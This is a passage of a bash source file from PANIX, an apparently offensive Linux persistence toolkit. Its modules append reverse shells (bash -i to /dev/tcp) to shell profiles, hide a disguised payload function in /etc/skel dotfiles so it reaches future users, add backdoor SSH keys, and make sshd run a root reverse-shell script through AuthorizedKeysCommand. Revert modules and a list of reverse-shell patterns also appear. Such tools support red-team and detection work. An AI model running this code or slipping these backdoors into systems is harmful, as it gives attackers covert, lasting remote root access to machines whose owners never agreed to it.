		"/usr/lib/binfmt.d"
	)

	for conf_dir in "${binfmt_conf_dirs[@]}"; do
		local conf_file="${conf_dir}/panix.conf"
		if [[ -f "$conf_file" ]]; then
			rm -f "$conf_file"
			echo "[+] Removed binfmt config: $conf_file"
			found=1
		fi
	done

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX Shadow SUID persistence artifacts found."
	else
		echo "[+] Shadow SUID persistence reverted."
	fi

	return 0
}

# Module: setup_shell_profile.sh
setup_shell_profile() {
	local profile_path=""
	local command=""
	local custom=0
	local default=0
	local ip=""
	local port=""

	usage_shell_profile() {
		echo "Usage: ./panix.sh --shell-profile [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default shell profile settings"
		echo "  --ip <ip>                    Specify IP address"
		echo "  --port <port>                Specify port number"
		echo "--custom                     Use custom shell profile settings (make sure they are valid!)"
		echo "  --path <path>                Specify custom profile path"
		echo "  --command <command>          Specify custom persistence command (no validation)"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--path )
				shift
				profile_path=$1
				;;
			--command )
				shift
				command=$1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "./panix.sh --shell-profile --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --shell-profile --custom --command \"(nohup bash -i > /dev/tcp/10.10.10.10/1337 0<&1 2>&1 &)\" --path \"/root/.bash_profile\""
				exit 0
				;;
			--help|-h)
				usage_shell_profile
				exit 0
				;;
			* )
				echo "Invalid option for --shell-profile: $1"
				echo "Try './panix.sh --shell-profile --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --shell-profile --help' for more information."
		exit 1
	elif [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --shell-profile --help' for more information."
			exit 1
		fi

		if check_root; then
			profile_path="/etc/profile"
		else
			local current_user=$(whoami)
			profile_path="/home/$current_user/.bash_profile"
		fi

		echo "(nohup bash -i > /dev/tcp/$ip/$port 0<&1 2>&1 &)" >> $profile_path
	elif [[ $custom -eq 1 ]]; then
		if [[ -z $profile_path || -z $command ]]; then
			echo "Error: --path and --command must be specified when using --custom."
			echo "Try './panix.sh --shell-profile --help' for more information."
			exit 1
		fi

		echo "$command" >> $profile_path
	else
		echo "Error: Either --default or --custom must be specified for --profile."
		echo "Try './panix.sh --shell-profile --help' for more information."
		exit 1
	fi

	echo "[+] Shell profile persistence established!"
}

# Revert Module: revert_shell_profile.sh
revert_shell_profile() {
	usage_revert_shell_profile() {
		echo "Usage: ./panix.sh --revert shell-profile"
		echo "Reverts any changes made by the setup_shell_profile module."
	}

	# Determine if the script is run as root
	if [[ "$(id -u)" -eq 0 ]]; then
		is_root=true
	else
		is_root=false
	fi

	# Function to backup a file if not already backed up
	backup_file() {
		local file_path="$1"
		if [[ -f "$file_path" && ! -f "${file_path}.backup" ]]; then
			cp "$file_path" "${file_path}.backup"
			echo "[+] Backup of $file_path created at ${file_path}.backup"
		elif [[ -f "$file_path" && -f "${file_path}.backup" ]]; then
			echo "[+] Backup of $file_path already exists at ${file_path}.backup"
		else
			echo "[-] File not found: $file_path. Skipping backup."
		fi
	}

	remove_lines_matching_pattern() {
		local pattern="$1"
		local file="$2"

		# Use '|' as the delimiter in sed to avoid conflict with '/'
		if grep -q "$pattern" "$file"; then
			sed -i "\|$pattern|d" "$file"
			echo "[+] Removed lines matching pattern: '$pattern' from $file"
		fi
	}

	# Define shell profile files to check
	system_shell_profiles=(
		"/etc/profile"
		"/etc/bash.bashrc"
		"/etc/zsh/zshrc"
		"/etc/profile.d/*.sh"
	)

	user_shell_profiles=(
		"$HOME/.bash_profile"
		"$HOME/.bashrc"
		"$HOME/.profile"
		"$HOME/.zshrc"
	)

	# Define malicious patterns indicative of a reverse shell
	malicious_patterns=(
		"nohup bash -i > /dev/tcp/"
		"setsid nohup bash -c 'bash -i >& /dev/tcp/"
		"bash -i >& /dev/tcp/"
		"bash -c 'sh -i >& /dev/tcp/"
		"bash -i > /dev/tcp/"
		"sh -i >& /dev/udp/"
		"bash -c 'bash -i >& /dev/tcp/"
		"bash -c 'sh -i >& /dev/udp/"
		"nohup setsid bash -c 'sh -i >& /dev/tcp/"
		"nohup setsid sh -c 'sh -i >& /dev/tcp/"
		"nohup setsid"
	)

	# Define system users to skip (modify this array if certain users should not be processed)
	system_users=("root" "daemon" "bin" "sys" "sync" "games" "man" "lp" "mail" "news" "uucp" "proxy" "www-data" "backup" "list" "irc" "gnats" "nobody" "systemd-network" "systemd-resolve" "syslog" "messagebus" "uuidd" "dnsmasq" "usbmux" "rtkit" "cups-pk-helper" "dnsmasq-dhcp" "sshd" "polkitd")

	# Function to check if a user is a system user
	is_system_user() {
		local user="$1"
		for sys_user in "${system_users[@]}"; do
			if [[ "$user" == "$sys_user" ]]; then
				return 0
			fi
		done
		return 1
	}

	# Function to process a single user's shell profiles
	process_user_shell_profiles() {
		local user_home="$1"
		local user_name="$2"

		echo "[+] Processing shell profiles for user '$user_name' at: $user_home"

		for profile in "${user_shell_profiles[@]}"; do
			# Replace $HOME with the actual user home directory
			local expanded_profile="${profile/#\$HOME/$user_home}"

			if [[ -f "$expanded_profile" ]]; then
				backup_file "$expanded_profile"
				for pattern in "${malicious_patterns[@]}"; do
					remove_lines_matching_pattern "$pattern" "$expanded_profile"
				done
			else
				echo "[-] Shell profile file not found: $expanded_profile. Skipping."
			fi
		done
	}

	# Function to process system-wide shell profiles
	process_system_shell_profiles() {
		echo "[+] Processing system-wide shell profiles."

		for profile in "${system_shell_profiles[@]}"; do
			# Handle wildcard profiles like /etc/profile.d/*.sh
			if [[ "$profile" == *.sh ]]; then
				for script in $profile; do
					if [[ -f "$script" ]]; then
						backup_file "$script"
						for pattern in "${malicious_patterns[@]}"; do
							remove_lines_matching_pattern "$pattern" "$script"
						done
					fi
				done
				continue
			fi

			if [[ -f "$profile" ]]; then
				echo "[+] Processing shell profile file: $profile"
				backup_file "$profile"
				for pattern in "${malicious_patterns[@]}"; do
					remove_lines_matching_pattern "$pattern" "$profile"
				done
			else
				echo "[-] Shell profile file not found: $profile. Skipping."
			fi
		done
	}

	# Main logic based on execution context
	if [[ "$is_root" == true ]]; then
		echo "[+] Running as root. Reverting shell profiles for root and all non-system users."

		# Revert system-wide shell profiles
		process_system_shell_profiles

		# Iterate over all user directories in /home
		for user_home in /home/*; do
			if [[ -d "$user_home" ]]; then
				user_name=$(basename "$user_home")
				if is_system_user "$user_name"; then
					echo "[-] Skipping system user '$user_name'."
					continue
				fi
				process_user_shell_profiles "$user_home" "$user_name"
			fi
		done
	else
		# Non-root execution: revert shell profiles for the current user only
		current_user=$(whoami)
		user_home=$(eval echo "~$current_user")
		echo "[+] Running as non-root. Reverting shell profiles for user '$current_user' at: $user_home"

		process_user_shell_profiles "$user_home" "$current_user"
	fi

	echo "[+] Shell profiles reverted successfully."
	echo "[!] Restart your shell sessions to apply changes."
	echo "[!] Run 'source /etc/profile' to apply changes system-wide (if applicable)."
	echo "[!] Run 'source ~/.bash_profile' or 'source ~/.bashrc' to apply changes to your user session."
	echo "[!] Run 'exec bash' or 'exec zsh' to restart the current shell session."

	return 0
}

# Module: setup_skel.sh
setup_skel() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# /etc/skel/ poisoning persistence.
	#
	# Injects a payload into the skeleton directory files that serve as
	# templates for new user accounts. When useradd / adduser creates a
	# new user, it copies /etc/skel/ contents into the new home directory.
	#
	# This is a forward-looking persistence technique:
	#   - Every future user created on the system inherits the payload
	#   - Survives cleanup of existing users' dotfiles
	#   - Defenders clean ~/.bashrc, ~/.profile etc. but forget about skel
	#   - Fires when the new user opens an interactive shell
	#   - Stacks with user provisioning in cloud/container environments
	#
	# The module injects into both .bashrc (interactive non-login shells)
	# and .profile (login shells) inside /etc/skel/ to ensure coverage
	# regardless of how the new user's shell is invoked.
	#
	# Root only: /etc/skel/ is owned by root.
	#
	# Cross-distro: /etc/skel/ is universal across Linux distributions.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_skel() {
		echo "Usage: ./panix.sh --skel [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --skel --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --skel --custom --payload 'nohup /tmp/backdoor.sh > /dev/null 2>&1 &'"
				exit 0
				;;
			--help|-h )
				usage_skel
				exit 0
				;;
			* )
				echo "Invalid option for --skel: $1"
				echo "Try './panix.sh --skel --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Root check
	# ================================================================

	if ! check_root; then
		echo "[-] Error: This technique requires root privileges."
		echo "    /etc/skel/ is owned by root."
		exit 1
	fi

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --skel --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --skel --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --skel --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --skel --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Verify /etc/skel/ exists
	# ================================================================

	local skel_dir="/etc/skel"

	if [[ ! -d "$skel_dir" ]]; then
		mkdir -p "$skel_dir"
		echo "[*] Created $skel_dir/"
	else
		echo "[*] Skeleton directory: $skel_dir/"
	fi

	# ================================================================
	# Step 2: Inject into skel dotfiles
	# ================================================================
	#
	# We inject into both .bashrc and .profile to cover:
	#   .bashrc  → interactive non-login shells (new terminal, bash)
	#   .profile → login shells (SSH, su -, console login)
	#
	# The payload is wrapped in a rate-limited function to avoid
	# firing repeatedly in rapid succession. A marker comment is
	# used for clean revert.

	local injected=0
	local marker="# PANIX_SKEL"
	local targets=(".bashrc" ".profile")

	for dotfile in "${targets[@]}"; do
		local target="${skel_dir}/${dotfile}"

		# Check if already injected
		if [[ -f "$target" ]] && grep -q "$marker" "$target" 2>/dev/null; then
			echo "[!] Already injected into $target — skipping."
			continue
		fi

		# Back up if the file exists
		if [[ -f "$target" ]]; then
			cp "$target" "${target}.panix.bak"
			echo "[*] Backed up $target"
		fi

		# Inject the payload block
		cat >> "$target" << SKEL_EOF

# System session initialization ${marker}_START
__skel_session_init() {
    local _f="/tmp/.skel_init_\$(id -u).lock"
    local _c=30
    if [ -f "\$_f" ]; then
        local _l=\$(stat -c %Y "\$_f" 2>/dev/null || echo 0)
        local _n=\$(date +%s)
        if [ \$((_n - _l)) -lt \$_c ]; then
            return 0
        fi
    fi
    touch "\$_f" 2>/dev/null
    ${payload} ${marker}
}
__skel_session_init
# ${marker}_END
SKEL_EOF

		echo "[+] Injected payload into $target"
		injected=$((injected + 1))
	done

	if [[ $injected -eq 0 ]]; then
		echo "[!] No files were modified (already injected)."
		return 0
	fi

	# ================================================================
	# Step 3: Show current skel contents
	# ================================================================

	echo ""
	echo "[*] Current /etc/skel/ contents:"
	ls -la "$skel_dir"/ 2>/dev/null | while read -r line; do
		echo "      $line"
	done

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] /etc/skel/ poisoning persistence established!"
	echo "[*] Modified files:"
	for dotfile in "${targets[@]}"; do
		[[ -f "${skel_dir}/${dotfile}" ]] && echo "      ${skel_dir}/${dotfile}"
	done
	echo ""
	echo "[*] This is a forward-looking persistence technique:"
	echo "    - Every NEW user created on this system inherits the payload"
	echo "    - useradd / adduser copies /etc/skel/ into new home directories"
	echo "    - Existing users are NOT affected (only future accounts)"
	echo "    - Survives cleanup of existing users' dotfiles"
	echo "    - Defenders typically clean ~/.bashrc but forget about /etc/skel/"
	echo ""
	echo "[*] Trigger conditions:"
	echo "    - useradd <username>"
	echo "    - adduser <username>"
	echo "    - Cloud provisioning (cloud-init user creation)"
	echo "    - Container user setup"
	echo ""
	echo "[*] The payload fires when the new user opens an interactive shell."
	echo "[*] Rate-limited to once per 30 seconds per user (lockfile per UID)."
	echo ""
	echo "[*] To test: create a test user and switch to their shell:"
	echo "    sudo useradd -m testuser"
	echo "    sudo su - testuser"
}

# Revert Module: revert_skel.sh
revert_skel() {
	usage_revert_skel() {
		echo "Usage: ./panix.sh --revert skel"
		echo "Reverts any changes made by the setup_skel module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local found=0
	local skel_dir="/etc/skel"
	local marker="PANIX_SKEL"
	local targets=(".bashrc" ".profile")

	# ================================================================
	# Step 1: Remove injected blocks from skel dotfiles
	# ================================================================

	for dotfile in "${targets[@]}"; do
		local target="${skel_dir}/${dotfile}"

		if [[ -f "$target" ]] && grep -q "$marker" "$target" 2>/dev/null; then
			# Remove the injected block between markers
			sed -i "/${marker}_START/,/${marker}_END/d" "$target"
			echo "[+] Removed payload from $target"
			found=1

			# If a backup exists and the file is now empty or only whitespace, restore it
			if [[ -f "${target}.panix.bak" ]]; then
				if [[ ! -s "$target" ]] || ! grep -qP '\S' "$target" 2>/dev/null; then
					mv "${target}.panix.bak" "$target"
					echo "[+] Restored $target from backup"
				else
					rm -f "${target}.panix.bak"
					echo "[+] Removed backup: ${target}.panix.bak"
				fi
			fi
		elif [[ -f "${target}.panix.bak" ]]; then
			rm -f "${target}.panix.bak"
			echo "[+] Removed orphaned backup: ${target}.panix.bak"
			found=1
		fi
	done

	# ================================================================
	# Step 2: Clean up lockfiles
	# ================================================================

	for lockfile in /tmp/.skel_init_*.lock; do
		if [[ -f "$lockfile" ]]; then
			rm -f "$lockfile"
			echo "[+] Removed lockfile: $lockfile"
			found=1
		fi
	done

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX /etc/skel/ poisoning artifacts found."
	else
		echo "[+] /etc/skel/ poisoning persistence reverted."
	fi

	return 0
}

# Module: setup_ssh_key.sh
setup_ssh_key() {
	local default=0
	local custom=0
	local target_user=""
	local ssh_dir=""
	local ssh_key_path=""

	usage_ssh_key() {
		if check_root; then
			echo "Usage: ./panix.sh --ssh-key [OPTIONS]"
			echo "Root User Options:"
			echo "--examples                   Display command examples"
			echo "--default                    Use default SSH key settings"
			echo "--custom                     Use custom SSH key settings"
			echo "  --user <user>               Specify user for custom SSH key"
		    echo "--help|-h                    Show this help message"
		else
			echo "Usage: ./panix.sh --ssh-key [OPTIONS]"
			echo "Low Privileged User Options:"
			echo "--examples                   Display command examples"
			echo "--default                    Use default SSH key settings"
		    echo "--help|-h                    Show this help message"
		fi
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--user )
				shift
				target_user=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "./panix.sh --ssh-key --default"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --ssh-key --custom --user victim"
				exit 0
				;;
			--help|-h)
				usage_ssh_key
				exit 0
				;;
			* )
				echo "Invalid option for --ssh-key: $1"
				echo "Try './panix.sh --ssh-key --help' for more information."
				exit 1
		esac
		shift
	done

	if ! command -v ssh-keygen &> /dev/null; then
		echo "Error: 'ssh-keygen' is not installed. Please install it to use this feature."
		exit 1
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --ssh-key --help' for more information."
		exit 1
	elif [[ $default -eq 1 ]]; then
		if check_root; then
			ssh_dir="/root/.ssh"
			ssh_key_path="$ssh_dir/id_rsa1822"
		else
			local current_user=$(whoami)
			ssh_dir="/home/$current_user/.ssh"
			ssh_key_path="$ssh_dir/id_rsa1822"
		fi

		mkdir -p $ssh_dir
		ssh-keygen -t rsa -b 2048 -f $ssh_key_path -N "" -q
		cat $ssh_key_path.pub >> $ssh_dir/authorized_keys
		echo "SSH key generated:"
		echo "Private key: $ssh_key_path"
		echo "Public key: ${ssh_key_path}.pub"

	elif [[ $custom -eq 1 ]]; then
		if [[ -z $target_user ]]; then
			echo "Error: --user must be specified when using --custom."
			echo "Try './panix.sh --ssh-key --help' for more information."
			exit 1
		fi

		if id -u $target_user &>/dev/null; then
			local user_home=$(eval echo ~$target_user)
			ssh_dir="$user_home/.ssh"
			ssh_key_path="$ssh_dir/id_rsa1822"

			mkdir -p $ssh_dir
			chown $target_user:$target_user $ssh_dir
			sudo -u $target_user ssh-keygen -t rsa -b 2048 -f $ssh_key_path -N "" -q
			cat $ssh_key_path.pub >> $ssh_dir/authorized_keys
			chown $target_user:$target_user $ssh_key_path $ssh_key_path.pub $ssh_dir/authorized_keys
			echo "SSH key generated for $target_user:"
			echo "Private key: $ssh_key_path"
			echo "Public key: ${ssh_key_path}.pub"
		else
			echo "Error: User $target_user does not exist."
			exit 1
		fi
	else
		echo "Error: Either --default or --custom must be specified for --ssh-key."
		echo "Try './panix.sh --ssh-key --help' for more information."
		exit 1
	fi

	echo "[+] SSH key persistence established!"
}

# Revert Module: revert_ssh_key.sh
revert_ssh_key() {
    usage_revert_ssh_key() {
        echo "Usage: ./panix.sh --revert ssh-key"
        echo "Reverts any changes made by the setup_ssh_key module."
    }

    # Determine if the script is run as root
    if [[ "$(id -u)" -eq 0 ]]; then
        is_root=true
    else
        is_root=false
    fi

    # Function to backup a file if not already backed up
    backup_file() {
        local file_path="$1"
        if [[ -f "$file_path" && ! -f "${file_path}.backup" ]]; then
            cp "$file_path" "${file_path}.backup"
            echo "[+] Backup of $file_path created at ${file_path}.backup"
        elif [[ -f "$file_path" && -f "${file_path}.backup" ]]; then
            echo "[!] Backup of $file_path already exists at ${file_path}.backup"
        else
            echo "[-] File not found: $file_path. Skipping backup."
        fi
    }

    # Function to remove a file if it exists
    remove_file() {
        local file_path="$1"
        if [[ -f "$file_path" ]]; then
            rm -f "$file_path"
            echo "[+] Removed file: $file_path"
        else
            echo "[-] File not found: $file_path"
        fi
    }

    # Function to remove a public key from authorized_keys
    remove_public_key() {
        local pub_key_content="$1"
        local auth_keys="$2"
        if grep -Fq "$pub_key_content" "$auth_keys"; then
            sed -i "\|$pub_key_content|d" "$auth_keys"
            echo "[+] Removed public key from: $auth_keys"
        else
            echo "[-] Public key not found in: $auth_keys"
        fi
    }

    # Function to process a single user's SSH keys
    process_user_ssh_keys() {
        local user_home="$1"
        local user_name="$2"

        local ssh_dir="$user_home/.ssh"
        local private_key_path="$ssh_dir/id_rsa1822"
        local public_key_path="$ssh_dir/id_rsa1822.pub"
        local authorized_keys_path="$ssh_dir/authorized_keys"

        # Check if .ssh directory exists
        if [[ ! -d "$ssh_dir" ]]; then
            echo "[-] .ssh directory not found for user '$user_name' at: $ssh_dir. Skipping."
            return
        fi

        # Backup authorized_keys
        if [[ -f "$authorized_keys_path" ]]; then
            backup_file "$authorized_keys_path"
        else
            echo "[-] authorized_keys file not found at: $authorized_keys_path. Skipping backup."
        fi

        # Check if public key exists
        if [[ -f "$public_key_path" ]]; then
            # Read the public key content
            pub_key_content=$(cat "$public_key_path")

            # Remove the public key entry from authorized_keys
            if [[ -f "$authorized_keys_path" ]]; then
                remove_public_key "$pub_key_content" "$authorized_keys_path"
            else
                echo "[-] authorized_keys file not found at: $authorized_keys_path. Skipping removal of public key."
            fi

            # Remove the SSH key files
            remove_file "$private_key_path"
            remove_file "$public_key_path"

            # Optionally, remove the .ssh directory if it's empty
            if [[ -d "$ssh_dir" ]]; then
                if [[ -z "$(ls -A "$ssh_dir")" ]]; then
                    rm -rf "$ssh_dir"
                    echo "[+] Removed empty .ssh directory: $ssh_dir"
                else
                    echo "[+] .ssh directory not empty after removals: $ssh_dir"
                fi
            fi
        else
            echo "[-] Public key file not found at: $public_key_path. Skipping removal from authorized_keys."
        fi
    }

    # Define system users to skip (if any). Modify this array if certain users should not be processed.
    system_users=("root" "daemon" "bin" "sys" "sync" "games" "man" "lp" "mail" "news" "uucp" "proxy" "www-data" "backup" "list" "irc" "gnats" "nobody" "systemd-network" "systemd-resolve" "syslog" "messagebus" "uuidd" "dnsmasq" "usbmux" "rtkit" "cups-pk-helper" "dnsmasq-dhcp" "sshd" "polkitd")

    # Function to check if a user is a system user
    is_system_user() {
        local user="$1"
        for sys_user in "${system_users[@]}"; do
            if [[ "$user" == "$sys_user" ]]; then
                return 0
            fi
        done
        return 1
    }

    # Collect users to process
    users_to_process=()

    if [[ "$is_root" == true ]]; then
        echo "[+] Running as root. Reverting SSH keys for root and all non-system users."

        # Add root user
        users_to_process+=("root")

        # Iterate over all user directories in /home
        for user_home in /home/*; do
            if [[ -d "$user_home" ]]; then
                user_name=$(basename "$user_home")
                if is_system_user "$user_name"; then
                    echo "[-] Skipping system user '$user_name'."
                    continue
                fi
                users_to_process+=("$user_name")
            fi
        done
    else
        # Non-root execution: process only the current user
        current_user=$(whoami)
        echo "[+] Running as non-root. Reverting SSH keys for user '$current_user'."
        users_to_process+=("$current_user")
    fi

    # Process each user
    for user in "${users_to_process[@]}"; do
        if [[ "$user" == "root" ]]; then
            user_home="/root"
        else
            user_home="/home/$user"
        fi

        echo "[+] Processing SSH keys for user '$user' at: $user_home/.ssh"
        process_user_ssh_keys "$user_home" "$user"
    done

    return 0
}

# Module: setup_sshd_opts.sh
setup_sshd_opts() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local script_path="/usr/local/bin/.panix-ak-cmd.sh"

	# SSHD_OPTS AuthorizedKeysCommand Proxy Persistence.
	#
	# Abuses the SSHD environment file (e.g. /etc/default/ssh or
	# /etc/sysconfig/sshd) to inject SSHD_OPTS that set
	# AuthorizedKeysCommand and AuthorizedKeysCommandUser.
	#
	# The AuthorizedKeysCommand script runs as root whenever an SSH
	# client presents a public key during authentication — before auth
	# completes. It fires the payload and exits 1 so sshd falls back
	# to normal auth (the user session is unaffected).
	#
	# IMPORTANT: The payload only fires when the connecting client has
	# an SSH key (e.g. ~/.ssh/id_ed25519). If no key is presented,
	# sshd skips pubkey auth entirely and the command never runs.
	# In practice, most SSH users/tools use key-based auth.
	#
	# The same approach works with AuthorizedPrincipalsCommand.
	#
	# Root only: requires write access to the sshd environment file
	# and ownership of the script by root.
	#
	# Ref: man sshd_config (AuthorizedKeysCommand, AuthorizedKeysCommandUser)
	# Ref: https://www.freedesktop.org/software/systemd/man/latest/systemd.exec.html#EnvironmentFile=

	usage_sshd_opts() {
		echo "Usage: ./panix.sh --sshd-opts [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --sshd-opts --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --sshd-opts --custom --payload 'nohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/1337 0>&1\" &'"
				exit 0
				;;
			--help|-h )
				usage_sshd_opts
				exit 0
				;;
			* )
				echo "Invalid option for --sshd-opts: $1"
				echo "Try './panix.sh --sshd-opts --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check — this technique modifies system-level sshd config
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		echo "The SSHD environment file and AuthorizedKeysCommand script must be owned by root."
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --sshd-opts --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --sshd-opts --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --sshd-opts --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --sshd-opts --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Locate the SSHD environment file
	# ================================================================
	# systemd unit files for sshd typically reference an EnvironmentFile:
	#   Debian/Ubuntu: /etc/default/ssh
	#   RHEL/CentOS/Fedora: /etc/sysconfig/sshd
	#   Arch: /etc/conf.d/sshd
	#
	# We auto-detect by inspecting the active sshd unit file first,
	# then fall back to well-known paths.

	local env_file=""
	local sshd_unit_name=""

	# Try to find the active sshd unit
	for candidate_unit in ssh sshd openssh-server; do
		if systemctl is-active "${candidate_unit}.service" &>/dev/null || \
		   systemctl is-enabled "${candidate_unit}.service" &>/dev/null; then
			sshd_unit_name="${candidate_unit}"
			break
		fi
	done

	if [[ -z "$sshd_unit_name" ]]; then
		echo "[-] Warning: Could not find an active or enabled sshd service."
		echo "    Falling back to well-known environment file paths."
	else
		echo "[*] Detected sshd unit: ${sshd_unit_name}.service"

		# Extract EnvironmentFile from the unit
		local unit_env_file
		unit_env_file=$(systemctl cat "${sshd_unit_name}.service" 2>/dev/null | \
			grep -oP 'EnvironmentFile=[-]?\K[^\s]+' | head -1)

		if [[ -n "$unit_env_file" ]]; then
			# Remove leading '-' if present (optional flag in systemd)
			unit_env_file="${unit_env_file#-}"
			env_file="$unit_env_file"
			echo "[*] Found EnvironmentFile directive: $env_file"
		fi
	fi

	# Fall back to well-known paths if not detected from unit
	if [[ -z "$env_file" ]]; then
		local known_env_files=(
			"/etc/default/ssh"
			"/etc/default/sshd"
			"/etc/sysconfig/sshd"
			"/etc/conf.d/sshd"
		)

		for candidate in "${known_env_files[@]}"; do
			if [[ -f "$candidate" ]]; then
				env_file="$candidate"
				echo "[*] Using existing environment file: $env_file"
				break
			fi
		done
	fi

	# If still not found, create the default for the distro
	if [[ -z "$env_file" ]]; then
		if [[ -d /etc/default ]]; then
			env_file="/etc/default/ssh"
		elif [[ -d /etc/sysconfig ]]; then
			env_file="/etc/sysconfig/sshd"
		elif [[ -d /etc/conf.d ]]; then
			env_file="/etc/conf.d/sshd"
		else
			env_file="/etc/default/ssh"
		fi
		echo "[*] No existing environment file found. Will create: $env_file"
	fi

	# ================================================================
	# Step 2: Check for conflicting AuthorizedKeysCommand in sshd_config
	# ================================================================
	# If sshd_config already has an AuthorizedKeysCommand set, the SSHD_OPTS
	# override may not take effect (sshd_config takes precedence over
	# command-line options for some directives). Warn the user.

	local sshd_config="/etc/ssh/sshd_config"
	if [[ -f "$sshd_config" ]]; then
		local existing_akc
		existing_akc=$(grep -E '^\s*AuthorizedKeysCommand\s+' "$sshd_config" 2>/dev/null | grep -v '^\s*#')
		if [[ -n "$existing_akc" ]]; then
			echo "[!] Warning: sshd_config already has AuthorizedKeysCommand set:"
			echo "    $existing_akc"
			echo "[!] The SSHD_OPTS injection may not override this."
			echo "[!] Consider removing/commenting it out in sshd_config for this technique to work."
		fi
	fi

	# ================================================================
	# Step 3: Create the AuthorizedKeysCommand script
	# ================================================================
	# This script:
	#   1. Fires the payload (backgrounded, non-blocking)
	#   2. Exits with code 1 — tells sshd "no keys found", so it falls
	#      back to normal authentication methods (password, other keys).
	#
	# Requirements (per sshd_config man page):
	#   - Must be owned by root
	#   - Must not be writable by group or others
	#   - Must be specified with an absolute path

	printf '#!/bin/sh\n# PANIX\n%s\nexit 1\n' "$payload" > "$script_path"
	chmod 0755 "$script_path"
	chown root:root "$script_path"
	echo "[+] Created AuthorizedKeysCommand script: $script_path"

	# ================================================================
	# Step 4: Inject SSHD_OPTS into the environment file
	# ================================================================
	# The SSHD_OPTS variable is read by the sshd systemd unit's
	# ExecStart= line (e.g. ExecStart=/usr/sbin/sshd -D $SSHD_OPTS).
	# We inject AuthorizedKeysCommand and AuthorizedKeysCommandUser.
	#
	# Backup the existing file if it has content and hasn't been
	# backed up by PANIX before.

	if [[ -f "$env_file" ]] && [[ -s "$env_file" ]] && ! grep -q "# PANIX" "$env_file" 2>/dev/null; then
